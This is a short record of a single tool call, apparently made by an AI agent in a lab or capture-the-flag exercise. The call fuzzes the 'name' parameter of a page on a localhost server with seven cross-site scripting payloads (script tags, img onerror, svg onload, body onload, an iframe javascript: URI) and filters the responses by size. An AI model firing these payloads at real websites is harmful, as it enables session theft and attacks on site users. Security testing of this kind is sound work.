# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量对比多种 XSS payload 的响应，筛除非 Failed 状态","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"exclude-size":"890-910","fuzztag":true,"identifier":"payload_matrix","max-body-size":1200,"query":{"name":"{{params(x)}}"},"timeout":10,"url":"http://127.0.0.1:32970/page","variables":{"x":["alert('XSS')","\u003cimg src=x onerror=alert('XSS')\u003e","\"\u003e\u003csvg onload=alert('XSS')\u003e","\u003cSCRIPT\u003ealert('XSS')\u003c/SCRIPT\u003e","\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e","\"\u003e\u003cbody onload=alert('XSS')\u003e","\u003ciframe src=javascript:alert('XSS')\u003e"]}},"identifier":"payload_matrix"}
```

